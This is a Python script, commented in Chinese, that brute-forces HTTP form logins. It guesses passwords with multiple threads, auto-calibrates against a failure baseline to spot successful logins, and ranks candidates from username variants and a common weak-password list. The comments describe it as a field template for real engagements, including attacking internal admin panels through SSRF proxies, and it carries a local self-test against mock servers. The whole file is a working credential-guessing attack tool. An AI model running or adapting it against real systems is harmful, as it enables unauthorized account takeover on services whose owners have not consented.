#!/usr/bin/env python3
"""http 表单登录爆破器(实战模板沉淀,静默漏报教训固化)

用法:
  python3 http_brute.py --url http://host/login --users admin,devops --mirror
  python3 http_brute.py --url http://host/login -u admin -P /REPO/tools/wordlists/corporate_weak.txt -t 12
  python3 http_brute.py --url ... --user-field account --pass-field passwd --cookie 'PHPSESSID=x' --extra 'csrf=abc'

要点(实战教训固化):
- 自动校准:先发一组必错凭据,失败响应做基线;后续响应与基线(去随机字段后)不一致=疑似命中
  (同时抓 302/Set-Cookie/新内容三种成功形态,免手工指定 fail-marker)
- 命中即停(abort 事件);候选排序:镜像对→同名变体→TIER1→全表交叉
- 默认线程 8:面板多为内网 Flask/gunicorn,注意别打挂(可 -t 4 收敛)
- 经 SSRF 代理(tunnel.php 之类)爆破时网速慢,优先:容器内起 perl 桥后直连,或直接换目标更快的面
"""
import argparse
import difflib
import os
import queue
import re
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request

TIER1 = ["", "123456", "password", "P@ssword", "P@ssw0rd", "admin123",
         "Admin@123", "1qaz@WSX", "Aa123456", "12345678", "888888", "111111"]

RANDOM_FIELDS = re.compile(
    r"(csrf|token|nonce|captcha|timestamp|_ts|date|time|request-id|trace)[^\"'=<>]{0,24}", re.I)


def load_words(spec, default):
    if not spec:
        return list(default)
    import os
    if os.path.exists(spec):  # 文件优先(相对/绝对都认),逗号串兜底
        with open(spec, encoding="utf-8", errors="ignore") as f:
            return [w.strip() for w in f if w.strip()]
    return [w.strip() for w in spec.split(",") if w.strip()]


def normalize(body):
    body = RANDOM_FIELDS.sub("<R>", body)
    body = re.sub(r"\d{2}:\d{2}:\d{2}", "<T>", body)
    body = re.sub(r"\d{10,13}", "<N>", body)
    return re.sub(r"\s+", " ", body)[:2000]


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None  # 不跟随:302/301 原样返回(登录成功=最强信号)

_OPENER = urllib.request.build_opener(_NoRedirect)

def post(url, fields, cookie=None, timeout=12):
    data = urllib.parse.urlencode(fields).encode()
    req = urllib.request.Request(url, data=data, method="POST")
    req.add_header("Content-Type", "application/x-www-form-urlencoded")
    req.add_header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64) wb/1.0")
    if cookie:
        req.add_header("Cookie", cookie)
    try:
        r = _OPENER.open(req, timeout=timeout)
        return r.status, dict(r.getheaders()), r.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers or {}), e.read().decode(errors="replace")


def build_candidates(users, passes, mirror):
    cands, seen = [], set()

    def add(u, p):
        if (u, p) not in seen:
            seen.add((u, p))
            cands.append((u, p))

    if mirror:
        for u in users:
            add(u, u)
            for suf in ("123", "@123", "123456", "@123456", "2023", "2024", "888"):
                add(u, u + suf)
                add(u, u.capitalize() + suf)
    for u in users:
        for p in TIER1:
            add(u, p)
    for u in users:
        for p in passes:
            add(u, p)
    return cands


def selftest() -> int:
    """埋靶回归:上场前自证命中检测可用(实战教训:静默 bug 会漏报真命中)"""
    import http.server
    import subprocess
    import tempfile

    class H1(http.server.BaseHTTPRequestHandler):  # 场景A:成功=302+Set-Cookie(标准型)
        def do_POST(self):
            n = int(self.headers.get("Content-Length", 0))
            f = dict(urllib.parse.parse_qsl(self.rfile.read(n).decode()))
            if f.get("username") == "admin" and f.get("password") == "Admin@123":
                self.send_response(302)
                self.send_header("Set-Cookie", "PHPSESSID=ok")
                self.send_header("Location", "/admin/dashboard.php")
                self.end_headers()
            else:
                b = b"<html><body><div class=error>bad</div></body></html>"
                self.send_response(200); self.send_header("Content-Length", str(len(b)))
                self.end_headers(); self.wfile.write(b)
        def log_message(self, *a): pass

    class H3(H1):  # 场景C:失败也带随机 session Cookie(实测形态),成功=302
        def do_POST(self):
            import uuid
            n = int(self.headers.get("Content-Length", 0))
            f = dict(urllib.parse.parse_qsl(self.rfile.read(n).decode()))
            if f.get("username") == "admin" and f.get("password") == "Admin@123":
                self.send_response(302)
                self.send_header("Set-Cookie", f"PHPSESSID={uuid.uuid4().hex}")
                self.send_header("Location", "/admin/dashboard.php")
                self.end_headers()
            else:
                b = b"<html><body><div class=error>bad</div></body></html>"
                self.send_response(200)
                self.send_header("Set-Cookie", f"PHPSESSID={uuid.uuid4().hex}")
                self.send_header("Content-Length", str(len(b)))
                self.end_headers(); self.wfile.write(b)

    class H2(H1):  # 场景B:成功=200 换内容(面板型)
        def do_POST(self):
            n = int(self.headers.get("Content-Length", 0))
            f = dict(urllib.parse.parse_qsl(self.rfile.read(n).decode()))
            if f.get("username") == "admin" and f.get("password") == "Admin@123":
                b = b"<html><body>welcome admin</body></html>"
                self.send_response(200); self.send_header("Content-Length", str(len(b)))
                self.end_headers(); self.wfile.write(b)
            else:
                b = b"<html><body><div class=error>bad</div></body></html>"
                self.send_response(200); self.send_header("Content-Length", str(len(b)))
                self.end_headers(); self.wfile.write(b)

    ok = True
    for name, handler in (("302+Set-Cookie", H1), ("200+换内容", H2), ("失败也带session-Cookie", H3)):
        srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), handler)
        port = srv.server_address[1]
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        r = subprocess.run(
            [sys.executable, __file__, "--url", f"http://127.0.0.1:{port}/login",
             "-u", "admin", "-t", "2", "--timeout", "4"],
            capture_output=True, text=True, timeout=60)
        hit = "HIT] admin : Admin@123" in r.stdout
        print(f"  [{name}] {'PASS' if hit else 'FAIL'} (exit={r.returncode})")
        if not hit:
            print(r.stdout[-400:], r.stderr[-200:])
        ok &= hit
        srv.shutdown()
    print("[selftest]", "全部 PASS" if ok else "存在 FAIL——禁止带病上场")
    return 0 if ok else 1


def main() -> int:
    ap = argparse.ArgumentParser(description="http 表单弱口令爆破(自动校准/命中即停)")
    ap.add_argument("--selftest", action="store_true", help="埋靶回归自检(上场前跑)")
    ap.add_argument("--url", help="目标登录 URL(--selftest 时可省)")
    ap.add_argument("-u", "--users", help="逗号列表或文件路径")
    ap.add_argument("-P", "--passes", help="逗号列表或文件路径(缺省=镜像模式)")
    ap.add_argument("--user-field", default="username")
    ap.add_argument("--pass-field", default="password")
    ap.add_argument("--extra", help="附加表单字段 k=v&k2=v2")
    ap.add_argument("--cookie", help="固定 Cookie 头")
    ap.add_argument("--fail-marker", help="手动指定失败标志串(缺省=自动校准)")
    ap.add_argument("--mirror", action="store_true")
    ap.add_argument("-t", "--threads", type=int, default=8)
    ap.add_argument("--timeout", type=float, default=12.0)
    ap.add_argument("--start-line", type=int, default=0, help="跳过前 N 个候选(断点续跑)")
    ap.add_argument("--proof", help="把候选/送达/未送达/命中写成 JSON，供 coverproof.py check")
    args = ap.parse_args()
    if args.selftest:
        return selftest()
    if not args.url:
        ap.error("--url 必填(或用 --selftest)")

    users = load_words(args.users, ["admin"]) or ["admin"]
    passes = load_words(args.passes, []) if args.passes else []
    mirror = args.mirror or not passes
    extra = dict(urllib.parse.parse_qsl(args.extra or ""))
    cands = build_candidates(users, passes, mirror)
    if args.start_line:
        cands = cands[args.start_line:]
        print(f"[*] 断点续跑:跳过前 {args.start_line} 个")
    print(f"[*] {args.url} users={len(users)} passes={len(passes) or '(mirror)'} "
          f"候选={len(cands)} 线程={args.threads}")

    # ---- 自动校准:两组必错凭据取失败基线 ----
    fail_marker = args.fail_marker
    baseline = None
    t_cal = time.time()
    if not fail_marker:
        calib = []
        for u, p in ((users[0], "zzq7-no-such-9pw"), (users[0] + "x", "zzq7-no-such-9pw")):
            st, hd, bd = post(args.url, {**extra, args.user_field: u, args.pass_field: p},
                              cookie=args.cookie, timeout=args.timeout)
            has_ck = any(k.lower() == "set-cookie" for k in hd)
            calib.append((st, normalize(bd), has_ck))
        if calib[0][0] != calib[1][0] or calib[0][1] != calib[1][1]:
            print("[!] 两组必错凭据响应不一致(可能有用户枚举/验证码),请手工检查:")
            print("    ", calib[0][0], calib[0][1][:120])
            print("    ", calib[1][0], calib[1][1][:120])
        baseline = calib[0]
        if baseline[2]:
            print("[*] 失败响应本就带 Set-Cookie(session 类)——Cookie 不再作命中信号")
        lat = (time.time() - t_cal) / 2 if (t_cal := locals().get("t_cal")) else None
        print(f"[*] 校准基线: status={baseline[0]} body[:100]={baseline[1][:100]!r}")
        if lat and lat > 0.2:
            eta = len(cands) / max(1, args.threads) * lat
            print(f"[*] 单请求延迟 {lat:.2f}s(疑似防爆破 sleep)→ 预计 {eta/60:.0f} 分钟;"
                  f"建议后台跑+定期查进度,勿用前台盲超时")

    q = queue.Queue()
    for c in cands:
        q.put(c)
    abort = threading.Event()
    hits, lock = [], threading.Lock()
    t0, tried, neterr = time.time(), [0], [0]

    def worker():
        while not abort.is_set():
            try:
                u, p = q.get_nowait()
            except queue.Empty:
                return
            with lock:
                tried[0] += 1
                n = tried[0]
            if n % 200 == 0:
                print(f"    … {n}/{len(cands)} ({time.time()-t0:.0f}s)", file=sys.stderr)
            try:
                st, hd, bd = post(args.url, {**extra, args.user_field: u, args.pass_field: p},
                                  cookie=args.cookie, timeout=args.timeout)
            except Exception as e:  # 网络/超时/重置:跳过不许死(线程死光=假"未命中")
                with lock:
                    neterr[0] += 1
                continue
            newck = (not baseline[2]) and any(k.lower() == "set-cookie" for k in hd)
            if fail_marker:
                ok = fail_marker not in bd
            else:
                ok = (st != baseline[0]) or newck or (normalize(bd) != baseline[1])
                # 相似度抑制仅当状态相同且无新 Set-Cookie(防验证码随机串误报)
                if ok and st == baseline[0] and not newck:
                    ratio = difflib.SequenceMatcher(None, normalize(bd), baseline[1]).quick_ratio()
                    if ratio > 0.97:
                        ok = False
            if ok:
                with lock:
                    hits.append((u, p, st, bd[:400], {k: v for k, v in hd.items()
                                                      if k.lower() in ("set-cookie", "location")}))
                print(f"\n[HIT] {u} : {p}  (status={st})")
                print("    headers:", hits[-1][4])
                print("    body:", re.sub(r"\s+", " ", bd[:300]))
                abort.set()
                with q.mutex:
                    q.queue.clear()
                return

    ths = [threading.Thread(target=worker, daemon=True) for _ in range(max(1, args.threads))]
    for t in ths:
        t.start()
    for t in ths:
        t.join()

    dt = time.time() - t0
    delivered = max(0, tried[0] - neterr[0])
    # 账要平：候选 = 送达 + 未送达 + 命中
    undelivered = max(0, len(cands) - delivered - len(hits))
    if args.proof:
        sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
        try:
            from proof import brute_proof, write_proof
        except ImportError:                     # 单独拷走脚本时也不能崩
            brute_proof = write_proof = None  # type: ignore[assignment]
        if brute_proof and write_proof:
            pr = brute_proof(tool="http_brute", target=args.url, candidates=len(cands),
                             delivered=delivered, undelivered=undelivered,
                             hits=[(u, p) for u, p, *_ in hits], elapsed=dt,
                             extra={"users": users, "threads": args.threads})
            if write_proof(args.proof, pr):
                print(f"[+] proof 落盘 {args.proof}：{pr['claim']}")
    if hits:
        print(f"[+] 完成:命中 {len(hits)}({tried[0]}/{len(cands)} 已试,{dt:.0f}s)")
        return 0
    if undelivered > len(cands) * 0.05:
        print(f"[!] 警告:未送达 {undelivered} 组(>5%),本次'未命中'结论不可信,建议重跑/加 --timeout")
    print(f"[-] 未命中({tried[0]}/{len(cands)} 已试,送达 {delivered},未送达 {undelivered},{dt:.0f}s)")
    return 1


if __name__ == "__main__":
    sys.exit(main())
